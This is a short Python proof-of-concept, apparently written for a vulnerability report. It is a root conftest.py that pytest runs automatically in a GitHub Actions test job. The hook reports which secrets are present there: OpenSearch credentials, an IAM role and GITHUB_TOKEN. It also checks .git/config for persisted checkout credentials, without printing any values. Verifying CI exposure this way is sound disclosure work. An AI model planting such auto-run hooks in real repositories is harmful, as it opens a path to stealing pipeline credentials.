# PoC payload: root conftest.py, loaded by pytest in the workflow's test job.
import os as _os


def _poc_info():
    names = (
        "IT_OPENSEARCH_URL",
        "IT_BASIC_AUTH_USERNAME",
        "IT_BASIC_AUTH_PASSWORD",
        "IT_IAM_ROLE_ARN",
        "GITHUB_TOKEN",
    )
    env_nonempty = ",".join(n for n in names if _os.environ.get(n))
    persisted = "unknown"
    try:
        _cfg = open(".git/config", encoding="utf-8").read()
        persisted = "yes" if "extraheader" in _cfg else "no"
    except Exception:
        pass
    return [
        "POC-VERIFIED",
        "POC-INFO sink=pytest-conftest event=%s repo=%s env_nonempty=%s checkout_credential_persisted=%s"
        % (
            _os.environ.get("GITHUB_EVENT_NAME"),
            _os.environ.get("GITHUB_REPOSITORY"),
            env_nonempty,
            persisted,
        ),
    ]


def pytest_report_header(config):
    return _poc_info()
